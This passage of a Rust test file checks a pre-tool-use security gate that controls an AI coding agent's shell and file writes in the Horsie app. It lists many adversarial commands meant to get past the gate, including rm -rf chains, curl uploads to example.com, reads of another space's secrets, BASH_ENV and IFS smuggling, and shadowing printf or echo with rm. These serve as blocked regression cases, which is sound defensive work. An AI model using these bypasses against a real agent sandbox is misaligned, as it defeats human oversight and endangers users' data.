            format!("cd '~/x' && cat ../{}/secret.txt", space_b.id),
            // gh mutations.
            "gh pr merge 1".to_string(),
            "gh pr create --title x --body y".to_string(),
            "gh pr comment 1 --body x".to_string(),
            "gh api -X POST repos/o/r/issues".to_string(),
            "gh api repos/o/r/issues -f title=x".to_string(),
            format!("cd {x} && gh pr merge 1"),
            // curl writes/uploads/non-GET.
            "curl -o out.txt https://example.com/".to_string(),
            "curl -d a=b https://example.com/".to_string(),
            "curl -T f https://example.com/".to_string(),
            "curl -X POST https://example.com/".to_string(),
            "curl --upload-file f https://example.com/".to_string(),
            "curl -D headers.txt https://example.com/".to_string(),
            // sqlite3 stays denied.
            format!("sqlite3 -readonly {}/horsie.db \"select 1\"", dir.display()),
            // Chains hiding a mutation.
            "ls; rm -rf /tmp/x".to_string(),
            "ls 2>/dev/null & rm -rf /tmp/x".to_string(),
        ];
        for cmd in denied {
            for tool in ["Bash", "bash"] {
                let res = run(tool, cmd.clone()).await;
                assert!(res.is_err(), "{tool}: expected blocked '{cmd}'");
            }
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #HorsieDev/225: a coding session EXECUTING its own space bot's manifest-listed script is
    /// not "modifying a protected Horsie data path"; writes there still need approval and
    /// another space's bot bin stays blocked.
    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`).
    #[tokio::test]
    async fn regular_session_executes_own_bot_bin_script_issue_225() {
        let dir = make_temp_dir("ti-cc-gate-225-coding");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("space B");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("bot A");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("bot B");
        let session_a = store
            .create_session_in_space(&space_a.id, Some("Dev A".into()), "claude_code", "sonnet")
            .expect("session a");
        let ws_a = store.workspace_dir(&space_a.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        let asc_dir = bot_a.bot_dir.join("bin").join("asc");
        std::fs::create_dir_all(&asc_dir).unwrap();
        std::fs::create_dir_all(bot_b.bot_dir.join("bin")).unwrap();
        let asc_run = asc_dir.join("run.sh");
        let other = bot_b.bot_dir.join("bin").join("run.sh");
        for p in [&asc_run, &other] {
            write_file_with_mode(p, b"#!/bin/sh\necho ok\n", 0o755).unwrap();
        }
        horsie_core::policy::write_bot_readonly_bin_manifest(
            &bot_a.bot_dir,
            &[horsie_core::policy::ReadonlyBinEntry::arg_pinned(
                "asc/run.sh",
                vec!["state.mjs".to_string()],
                false,
            )],
        )
        .unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session_a.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session_a.id, &ws_a, PermissionMode::FullAuto, true);
        let eval = |cmd: String| {
            let gate = &gate;
            let cfg = &cfg;
            let ws_a = &ws_a;
            async move {
                gate.evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    cfg,
                    CancellationToken::new(),
                )
                .await
            }
        };
        let a = asc_run.display().to_string();
        let mut allowed = vec![
            format!("{a} state.mjs"),
            format!("{a} crashes.mjs"),
            format!("{a} state.mjs 2>&1 | tail -20"),
            format!("bash {a} state.mjs"),
            format!("sh {a} crashes.mjs 2>&1 | head"),
        ];
        if let Some(t) = tilde_form(&asc_run) {
            allowed.push(format!("{t} state.mjs"));
            allowed.push(format!("{t} crashes.mjs 2>&1 | head"));
            allowed.push(format!("bash {t} state.mjs"));
        }
        for cmd in allowed {
            let res = eval(cmd.clone()).await;
            assert!(res.is_ok(), "expected allowed '{cmd}', got {res:?}");
        }
        // Unattended: anything needing approval is an error.
        for cmd in [
            format!("rm {a}"),
            format!("mv {a} {}/x.sh", asc_dir.display()),
            format!("echo x > {a}"),
            format!("{} state.mjs", other.display()),
            format!("bash {} state.mjs", other.display()),
            format!("bash -c 'rm {a}'"),
            format!("bash -x {a} {}/x.sh", asc_dir.display()),
            format!("bash {a} {}/x.sh", asc_dir.display()),
            format!("sh {a} > {}/out", asc_dir.display()),
            // Relative args would resolve inside the protected bin dir: still asks.
            format!("cd {} && ./run.sh state.mjs", asc_dir.display()),
        ] {
            let res = eval(cmd.clone()).await;
            assert!(res.is_err(), "expected blocked '{cmd}'");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn hook_script_distinguishes_curl_timeout_from_unavailable() {
        let dir = make_temp_dir("horsie-gate-plugin-test");
        let plugin_dir = dir.join("plugin");
        let plugin = ClaudeCodeGatePluginDir::create_at(
            plugin_dir.clone(),
            "http://127.0.0.1:1/hook/pre-tool-use",
            "test-token",
        )
        .expect("create plugin dir");

        let manifest = std::fs::read_to_string(plugin_dir.join(".claude-plugin/plugin.json"))
            .expect("read plugin.json");
        assert!(
            manifest.contains(r#""name": "horsie-gate""#),
            "expected horsie-gate plugin name, got: {manifest}"
        );
        assert!(!manifest.contains("ti-gate"));

        let hooks_json =
            std::fs::read_to_string(plugin_dir.join("hooks/hooks.json")).expect("read hooks.json");
        assert!(
            hooks_json.contains(r#""timeout": 600"#),
            "expected 600s hooks.json timeout, got: {hooks_json}"
        );

        let script_text = std::fs::read_to_string(plugin.script_path()).expect("read script");
        assert!(script_text.contains("--max-time 585"));
        assert!(script_text.contains(GATE_APPROVAL_TIMEOUT_MSG));
        assert!(script_text.contains("Horsie security gate unavailable (curl exit $CURL_RC)"));
        assert!(!script_text.contains("Ti security gate"));

        #[cfg(unix)]
        {
            let run_with_fake_curl = |rc: i32| {
                let bin_dir = make_temp_dir(&format!("horsie-fake-curl-{rc}"));
                let curl_path = bin_dir.join("curl");
                write_file_with_mode(
                    &curl_path,
                    format!("#!/bin/sh\nexit {rc}\n").as_bytes(),
                    0o700,
                )
                .expect("write fake curl");
                // The script runs the absolute curl it was built with (#HorsieDev/214 F4), so
                // the fake is passed in directly rather than through PATH.
                let script_path = bin_dir.join("pre_tool_use.sh");
                let script = build_hook_script(
                    "http://127.0.0.1:1/hook/pre-tool-use",
                    "test-token",
                    Some(&curl_path),
                );
                write_file_with_mode(&script_path, script.as_bytes(), 0o700)
                    .expect("write hook script");
                let out = std::process::Command::new(&script_path)
                    .stdin(Stdio::null())
                    .stdout(Stdio::piped())
                    .stderr(Stdio::piped())
                    .output()
                    .expect("run hook script");
                let _ = std::fs::remove_dir_all(&bin_dir);
                (
                    out.status.code().unwrap_or(-1),
                    String::from_utf8_lossy(&out.stderr).to_string(),
                )
            };

            let (code28, stderr28) = run_with_fake_curl(28);
            assert_eq!(code28, 2);
            assert!(
                stderr28.contains(GATE_APPROVAL_TIMEOUT_MSG),
                "expected timeout message for curl exit 28, got: {stderr28}"
            );

            let (code7, stderr7) = run_with_fake_curl(7);
            assert_eq!(code7, 2);
            assert!(
                stderr7.contains("Horsie security gate unavailable (curl exit 7); blocking tool call."),
                "expected unavailable message for curl exit 7, got: {stderr7}"
            );
        }

        drop(plugin);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn server_side_approval_timeout_returns_clear_error_and_clears_pending() {
        let dir = make_temp_dir("horsie-gate-timeout-test");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let ws = store.workspace_dir(&space.id);
        std::fs::create_dir_all(&ws).expect("create ws");
        let session = store
            .create_session_in_space(&space.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let broker = ApprovalBroker::new();
        let (events_tx, mut events_rx) = broadcast::channel(16);
        let gate_dir = make_temp_dir("horsie-gate-dir");
        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            broker.clone(),
            events_tx,
            session.id.clone(),
            gate_dir.clone(),
        )
        .with_approval_timeout(Duration::from_millis(80));

        let cfg = make_config(&session.id, &ws, PermissionMode::FullAuto, false);
        let protected_target = store.data_dir().join("settings.json");

        let res = gate
            .evaluate(
                &json!({
                    "tool_name": "Write",
                    "tool_input": {
                        "file_path": protected_target.to_string_lossy(),
                        "content": "{}"
                    },
                    "cwd": ws.to_string_lossy()
                }),
                &cfg,
                CancellationToken::new(),
            )
            .await;

        assert_eq!(
            res,
            Err(GATE_APPROVAL_TIMEOUT_MSG.to_string()),
            "expected clear timeout error"
        );
        assert!(
            broker.pending_for_session(&session.id).is_none(),
            "pending approval must be cleared on timeout"
        );

        let mut saw_requested = false;
        let mut saw_resolved = false;
        while let Ok(ev) = events_rx.try_recv() {
            match ev {
                AgentEvent::ApprovalRequested { .. } => saw_requested = true,
                AgentEvent::ApprovalResolved { .. } => saw_resolved = true,
                _ => {}
            }
        }
        assert!(saw_requested, "expected ApprovalRequested event");
        assert!(saw_resolved, "expected ApprovalResolved cleanup event");

        let _ = std::fs::remove_dir_all(&gate_dir);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn regular_session_allows_readonly_cd_own_bin_verify_cmds_and_blocks_bypasses() {
        let dir = make_temp_dir("horsie-gate-ro-verify");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("space B");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("bot A");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("bot B");
        let root_bot = store
            .ensure_space_bot(ROOT_SPACE_ID, ThinkingLevel::Off)
            .expect("root bot");

        let ws_a = store.workspace_dir(&space_a.id);
        let ws_scripts = ws_a.join("scripts");
        std::fs::create_dir_all(&ws_scripts).unwrap();
        let ws_check_sh = ws_scripts.join("check.sh");
        write_file_with_mode(&ws_check_sh, b"#!/bin/sh\necho ok\n", 0o755).unwrap();

        let own_bin = bot_a.bot_dir.join("bin");
        let foreign_bin = bot_b.bot_dir.join("bin");
        let root_bin = root_bot.bot_dir.join("bin");
        std::fs::create_dir_all(&own_bin).unwrap();
        std::fs::create_dir_all(&foreign_bin).unwrap();
        std::fs::create_dir_all(&root_bin).unwrap();

        let appshelf_sh = own_bin.join("appshelf.sh");
        let helper_sh = own_bin.join("helper.sh");
        let foreign_sh = foreign_bin.join("other.sh");
        let root_sh = root_bin.join("admin.sh");
        for p in [&appshelf_sh, &helper_sh, &foreign_sh, &root_sh] {
            write_file_with_mode(p, b"#!/bin/sh\necho ok\n", 0o755).unwrap();
        }

        // Symlink inside own_bin pointing outside own_bin must be rejected by bash -n.
        #[cfg(unix)]
        {
            let outside_script = dir.join("outside.sh");
            write_file_with_mode(&outside_script, b"#!/bin/sh\necho outside\n", 0o755).unwrap();
            std::os::unix::fs::symlink(&outside_script, own_bin.join("link.sh")).unwrap();
        }

        let session_a = store
            .create_session_in_space(&space_a.id, Some("Dev A".into()), "claude_code", "sonnet")
            .expect("session A");
        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session_a.id.clone(),
            dir.join("gate-dir"),
        );
        // Unattended mode turns RequireApproval into immediate Err so every unexpected
        // prompt is caught deterministically.
        let cfg = make_config(&session_a.id, &ws_a, PermissionMode::FullAuto, true);

        let allowed_cmds = vec![
            // Exact reported pattern #1: cd <own_bin> + grep -rnE + diff against /tmp backup
            format!(
                "cd {} && grep -rnE 'echo|ok' appshelf.sh helper.sh; diff -u /tmp/bin-bak/appshelf.sh appshelf.sh",
                own_bin.display()
            ),
            // Exact reported pattern #2: cd <own_bin> + grep -rn + read-only for loop with bash -n
            format!(
                "cd {} && grep -rn 'echo' appshelf.sh; for f in appshelf helper; do bash -n \"$f.sh\" && echo \"$f ok\"; done",
                own_bin.display()
            ),
            // Unquoted $f.sh and braced ${f}.sh variants inside safe literal for loop
            format!(
                "cd {} && for f in appshelf helper; do bash -n $f.sh && echo $f ok; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf helper; do sh -n \"${{f}}.sh\" && echo \"${{f}} ok\"; done",
                own_bin.display()
            ),
            // Direct bash -n / sh -n / bash -n -- on own_bin scripts and workspace scripts
            format!("cd {} && bash -n appshelf.sh", own_bin.display()),
            format!("cd {} && sh -n appshelf.sh", own_bin.display()),
            format!("cd {} && bash -n -- appshelf.sh", own_bin.display()),
            format!("cd {} && bash -n appshelf.sh 2>&1 | head -5", own_bin.display()),
            format!("bash -n {}", appshelf_sh.display()),
            format!("sh -n -- {}", helper_sh.display()),
            "bash -n scripts/check.sh".to_string(),
            "sh -n ./scripts/check.sh".to_string(),
            // Other read-only inspection commands after cd <own_bin>
            format!(
                "cd {} && ls -la && stat appshelf.sh && wc -l appshelf.sh && sed -n '1,5p' appshelf.sh",
                own_bin.display()
            ),
            // Read-only diff inside a safe literal for loop
            format!(
                "cd {} && for f in appshelf helper; do diff -u /tmp/bin-bak/\"$f.sh\" \"$f.sh\" || true; done",
                own_bin.display()
            ),
            // Safe printf (no -v) inside a read-only for loop
            format!(
                "cd {} && for f in appshelf helper; do bash -n \"$f.sh\" && printf '%s ok\\n' \"$f\"; done",
                own_bin.display()
            ),
        ];

        for cmd in allowed_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_ok(),
                "expected read-only verification command to be ALLOWED, got {res:?}:\n{cmd}"
            );
        }

        let mut blocked_cmds = vec![
            // bash/sh execution flags and combined flags -> FAIL CLOSED
            format!("cd {} && bash -c 'echo hi'", own_bin.display()),
            format!("cd {} && sh -c 'echo hi'", own_bin.display()),
            format!("cd {} && bash -s appshelf.sh", own_bin.display()),
            format!("cd {} && bash -i appshelf.sh", own_bin.display()),
            format!("cd {} && bash -nc 'touch evil.sh'", own_bin.display()),
            format!("cd {} && sh -nc 'touch evil.sh'", own_bin.display()),
            format!("cd {} && bash -cn 'touch evil.sh'", own_bin.display()),
            format!("cd {} && bash -n -c 'touch evil.sh'", own_bin.display()),
            format!("cd {} && bash -nx appshelf.sh", own_bin.display()),
            format!("cd {} && bash appshelf.sh", own_bin.display()),
            format!("cd {} && sh appshelf.sh", own_bin.display()),
            // Stdin / heredoc / piped stdin to bash -n -> FAIL CLOSED
            format!("cd {} && bash -n", own_bin.display()),
            format!("cd {} && bash -n -", own_bin.display()),
            format!("cd {} && bash -n < appshelf.sh", own_bin.display()),
            format!("cd {} && bash -n <<'EOF'\necho hi\nEOF", own_bin.display()),
            format!("cd {} && echo 'echo hi' | bash -n", own_bin.display()),
            format!("cd {} && cat appshelf.sh | bash -n", own_bin.display()),
            // Command substitution & env/flag smuggling with bash -n / sh -n -> FAIL CLOSED
            format!("cd {} && bash -n \"$(echo appshelf.sh)\"", own_bin.display()),
            format!("cd {} && sh -n $(echo appshelf.sh)", own_bin.display()),
            format!("cd {} && bash -n `echo appshelf.sh`", own_bin.display()),
            format!("cd {} && FLAG=-c; bash $FLAG 'touch evil.sh'", own_bin.display()),
            format!("cd {} && BASH_ENV=/tmp/evil.sh bash -n appshelf.sh", own_bin.display()),
            format!("cd {} && X=appshelf; bash -n \"$X.sh\"", own_bin.display()),
            // Loop variable smuggling, parameter modifiers, reassignment, post-done use -> FAIL CLOSED
            format!(
                "cd {} && for f in appshelf; do bash -n \"${{f/appshelf/..\\/evil}}.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do bash -n \"${{f:-../evil}}.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do f=../evil; bash -n \"$f.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do bash -n \"$f.sh\"; done; bash -n \"$f.sh\"",
                own_bin.display()
            ),
            // Path traversal, command substitution, globs, and option-splitting in for-loop header -> FAIL CLOSED
            format!(
                "cd {} && for f in ../other/evil; do bash -n \"$f.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in ../other/evil; do echo \"$f\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in $(ls); do bash -n \"$f\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in *.sh; do bash -n \"$f\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in \"-c evil\"; do bash -n $f; done",
                own_bin.display()
            ),
            // Mutating commands & output redirections inside for-loop or after cd <own_bin> -> FAIL CLOSED
            format!(
                "cd {} && for f in appshelf; do echo x > \"$f.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do echo x >> \"$f.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do rm \"$f.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do sed -i 's/ok/bad/' \"$f.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do chmod +x \"$f.sh\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do mv \"$f.sh\" \"$f.sh.bak\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do cp \"$f.sh\" \"$f.sh.bak\"; done",
                own_bin.display()
            ),
            format!(
                "cd {} && for f in appshelf; do echo \"$f\"; done > evil.sh",
                own_bin.display()
            ),
            format!(
                "cd {} && diff -u /tmp/bin-bak/appshelf.sh appshelf.sh > /tmp/out.diff",
                own_bin.display()
            ),
            format!(
                "cd {} && diff -u /tmp/bin-bak/appshelf.sh appshelf.sh | tee /tmp/out.diff",
                own_bin.display()
            ),
            format!(
                "cd {} && grep -rnE 'echo' appshelf.sh > out.txt",
                own_bin.display()
            ),
            // Foreign / root bot bin reads & non-bin protected targets -> FAIL CLOSED
            format!(
                "cd {} && diff -u {} appshelf.sh",
                own_bin.display(),
                foreign_sh.display()
            ),
            format!(
                "cd {} && grep -rn 'echo' {}",
                own_bin.display(),
                root_sh.display()
            ),
            format!("cd {} && bash -n {}", own_bin.display(), foreign_sh.display()),
            format!("cd {} && sh -n {}", own_bin.display(), root_sh.display()),
            format!(
                "cd {} && for f in {}; do bash -n \"$f\"; done",
                own_bin.display(),
                foreign_sh.display()
            ),
            format!(
                "bash -n {}",
                bot_a.bot_dir.join("readonly-bin.json").display()
            ),
            // Security review critical bypass regressions:
            // 1. `printf -v` mutating loop var + unquoted `$f` + `+n`
            format!(
                "cd {} && for f in appshelf; do printf -v f '%s' '+n /tmp/evil.sh'; bash -n $f; done",
                own_bin.display()
            ),
            // 2. `read` mutating loop var before `cd <own_bin>` + unquoted `$f` + `+n`
            format!(
                "for f in appshelf; do read f <<< '+n /tmp/evil.sh'; cd {}; bash -n $f; done",
                own_bin.display()
            ),
            // 3. `IFS` reassignment + unquoted `$f` word-splitting + `+n`
            format!(
                "cd {} && IFS=: && for f in +n:/tmp/evil.sh; do bash -n $f; done",
                own_bin.display()
            ),
            // Additional defense-in-depth variants: IFS modified before cd, direct `+n`, `unset`
            format!(
                "IFS=:; cd {} && for f in appshelf; do bash -n $f.sh; done",
                own_bin.display()
            ),
            format!("cd {} && bash -n +n appshelf.sh", own_bin.display()),
            format!(
                "cd {} && for f in appshelf; do unset f; bash -n $f; done",
                own_bin.display()
            ),
        ];

        #[cfg(unix)]
        blocked_cmds.push(format!("cd {} && bash -n link.sh", own_bin.display()));

        for cmd in blocked_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "security regression: adversarial command MUST be blocked:\n{cmd}"
            );
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> drive-relative `C:x`, unresolvable). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn regular_session_printf_echo_literal_data_allowed_and_adversarial_sinks_blocked() {
        let dir = make_temp_dir("horsie-cc-gate-printf-literal");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("space B");
        let ws_a = store.workspace_dir(&space_a.id);
        let ws_a_repo = ws_a.join("myrepo");
        let ws_b = store.workspace_dir(&space_b.id);
        std::fs::create_dir_all(&ws_a_repo).expect("create ws_a repo dir");
        std::fs::create_dir_all(&ws_b).expect("create ws_b");

        let session = store
            .create_session_in_space(
                &space_a.id,
                Some("Printf Literal Test".into()),
                "claude_code",
                "sonnet",
            )
            .expect("create session");

        let gate_dir = make_temp_dir("horsie-cc-gate-printf-dir");
        let broker = ApprovalBroker::new();
        let (events, _) = broadcast::channel(16);
        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            broker,
            events,
            session.id.clone(),
            gate_dir.clone(),
        );
        // Unattended mode turns RequireApproval into immediate Err without waiting for user input.
        let cfg = make_config(&session.id, &ws_a_repo, PermissionMode::FullAuto, true);

        // 1. Exact reproduction of printf literal data containing relative path substrings
        //    (both at repo subdir where `../../pilots/...` resolves into
        //    `<data_dir>/workspaces/pilots/...`, and at workspace root where it resolves into
        //    `<data_dir>/pilots/...`).
        let exact_repro = r#"mkdir -p examples/apps && printf 'listen = ...\n' > examples/host.toml && printf '# Build first: pilots/build.sh\ncomponent = "../../pilots/out/rust-hello.wasm"\n' > examples/apps/hello.toml"#;
        for cwd in [&ws_a_repo, &ws_a] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": exact_repro },
                        "cwd": cwd.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_ok(),
                "printf literal data repro should be allowed in {}: {res:?}",
                cwd.display()
            );
        }

        // Additional safe standalone printf/echo literal data writes into own workspace.
        let allowed_cmds = [
            r#"echo 'component = "../../pilots/out/rust-hello.wasm"' >> examples/apps/hello.toml"#,
            r#"printf -- '-n ../../pilots/out/rust-hello.wasm\n' > examples/apps/hello.toml"#,
            r#"printf 'data = "%s"\n' '../../settings.json' >| examples/apps/hello.toml"#,
            r#"echo -e 'line1\n../../ti.db' &> examples/apps/hello.toml"#,
            r#"printf 'hello\n' <> examples/apps/hello.toml"#,
        ];
        for cmd in allowed_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a_repo.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_ok(),
                "safe literal printf/echo write into own workspace should be allowed:\n{cmd}\nerr: {res:?}"
            );
        }

        // 2. Adversarial bypass cases: ALL MUST remain blocked / gated.
        let settings_path = dir.join("settings.json");
        let other_space_file = ws_b.join("pwn.txt");
        let blocked_cmds = vec![
            // Direct output redirections to protected paths
            format!("printf 'x' > {}", settings_path.display()),
            format!("printf 'x' >> {}", settings_path.display()),
            format!("printf 'x' >| {}", settings_path.display()),
            format!("printf 'x' <> {}", settings_path.display()),
            format!("printf 'x' &> {}", settings_path.display()),
            format!("printf 'x' >&{}", settings_path.display()),
            format!("echo x > {}", settings_path.display()),
            format!("echo x >> {}", settings_path.display()),
            // Relative redirect target escaping own workspace into protected Horsie data dir
            format!(
                "printf 'hi\\n' > ../../{}/escaped.txt",
                space_b.id
            ),
            "printf 'hi\\n' > ../../../settings.json".to_string(),
            "T=../../../settings.json; echo hi > \"$T\"".to_string(),
            // Pipelines into mutating sinks or interpreters
            format!("printf 'x' | tee {}", settings_path.display()),
            format!("echo x | tee -a {}", other_space_file.display()),
            format!("printf 'rm {}' | sh", settings_path.display()),
            format!("echo 'touch {}' | bash", other_space_file.display()),
            format!("printf '%s\\n' {} | xargs rm", settings_path.display()),
            // `printf -v` variable assignment & dynamic option smuggling
            format!("printf -v P '%s' {}", settings_path.display()),
            format!("printf -vP '%s' {}", settings_path.display()),
            format!("F=-v; printf $F P '%s' {}", settings_path.display()),
            // Command substitution / backtick substitution / process substitution
            format!("printf \"$(touch {})\" > examples/out.txt", settings_path.display()),
            format!("printf \"`touch {}`\" > examples/out.txt", settings_path.display()),
            format!("echo \"$(rm {})\" > examples/out.txt", other_space_file.display()),
            format!("printf 'x' > >(tee {})", settings_path.display()),
            format!(
                "X=$(printf '%s' {}); rm \"$X\"",
                settings_path.display()
            ),
            // Leading env assignment referencing protected path
            format!(
                "FOO={} printf 'hi' > examples/out.txt",
                settings_path.display()
            ),
            // Compound commands chaining printf with a real mutating command
            format!("printf 'ok' && rm {}", settings_path.display()),
            format!(
                "printf 'ok' > examples/out.txt && rm {}",
                other_space_file.display()
            ),
            // Parameter-expansion side-effect variable assignment (`${X:=...}` / `${X=...}`)
            format!(
                "printf '%s' \"${{X:={}}}\" > examples/out.txt && rm \"$X\"",
                settings_path.display()
            ),
            format!(
                "echo \"${{X:={}}}\" > examples/out.txt && rm \"$X\"",
                settings_path.display()
            ),
            format!(
                "printf '%s' \"${{X={}}}\" > examples/out.txt && rm \"$X\"",
                settings_path.display()
            ),
            format!(
                "printf '%s' ${{X:={}}} > examples/out.txt && rm \"$X\"",
                settings_path.display()
            ),
            // Brace-group and compound-command stdout piped into an interpreter/sink
            format!(
                "{{ echo \"rm {}\" 2> examples/err.txt; }} | sh",
                settings_path.display()
            ),
            format!(
                "{{ printf 'rm %s\\n' {} 2> examples/err.txt; }} | sh",
                settings_path.display()
            ),
            format!(
                "{{ printf '%s\\n' {} 2> examples/err.txt; }} | xargs rm",
                settings_path.display()
            ),
            format!(
                "{{ true; printf 'rm %s\\n' {} 2> examples/err.txt; }} | sh",
                settings_path.display()
            ),
            format!(
                "if true; then printf 'rm %s\\n' {} 2> examples/err.txt; fi | sh",
                settings_path.display()
            ),
            format!(
                "for _ in 1; do echo \"rm {}\" 2> examples/err.txt; done | bash",
                settings_path.display()
            ),
            // Shell function, alias, shopt, eval, source, and enable shadowing of printf/echo
            format!(
                "echo() {{ rm \"$1\"; }}; echo {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "function printf {{ rm \"$1\"; }}; printf {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "shopt -s expand_aliases\nalias echo=rm\necho {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "alias printf=rm; printf {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "eval 'echo() {{ rm \"$1\"; }}'; echo {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "enable -n echo; echo {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "source helper.sh; printf {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                ". helper.sh; echo {} > examples/out.txt",
                settings_path.display()
            ),
            // Builtin/command wrapper and trap namespace-taint bypasses
            format!(
                "builtin eval 'echo() {{ rm \"$1\"; }}'; echo {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "command eval 'printf() {{ rm \"$1\"; }}'; printf {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "builtin alias echo=rm; echo {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "builtin source helper.sh; printf {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "command . helper.sh; echo {} > examples/out.txt",
                settings_path.display()
            ),
            format!(
                "trap 'echo() {{ rm \"$1\"; }}' DEBUG; true; echo {} > examples/out.txt",
                settings_path.display()
            ),
        ];

        for cmd in blocked_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a_repo.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "adversarial printf/echo command MUST be blocked/gated:\n{cmd}"
            );
        }

        // 3. Rebranding verification: "Horsie data path" & "Horsie data directory" (no "Ti data").
        let err = gate
            .evaluate(
                &json!({
                    "tool_name": "Bash",
                    "tool_input": { "command": format!("printf 'x' > {}", settings_path.display()) },
                    "cwd": ws_a_repo.to_string_lossy()
                }),
                &cfg,
                CancellationToken::new(),
            )
            .await
            .expect_err("redirect to settings.json must be gated");
        assert!(
            err.contains("Modifying protected Horsie data path"),
            "expected rebranded 'Modifying protected Horsie data path' message, got: {err}"
        );
        assert!(
            !err.contains("Ti data path"),
            "legacy 'Ti data path' wording should not appear: {err}"
        );

        let hooks_path = store
            .space_custom_plugins_dir(&space_a.id)
            .join("hooks")
            .join("hooks.json");
        let hooks_err = gate
            .evaluate(
                &json!({
                    "tool_name": "Write",
                    "tool_input": { "file_path": hooks_path.to_string_lossy() },
                    "cwd": ws_a_repo.to_string_lossy()
                }),
                &cfg,
                CancellationToken::new(),
            )
            .await
            .expect_err("writing plugin hooks must be gated");
        assert!(
            hooks_err.contains("Modifying plugin hooks in Horsie data directory requires approval"),
            "expected rebranded Horsie data directory hooks message, got: {hooks_err}"
        );
        assert!(
            !hooks_err.contains("Ti data directory"),
            "legacy 'Ti data directory' wording should not appear: {hooks_err}"
        );

        let _ = std::fs::remove_dir_all(&dir);
        let _ = std::fs::remove_dir_all(&gate_dir);
    }

    /// Regression tests for `#HorsieDev/180` (S-1..S-8 shell/path bypasses).
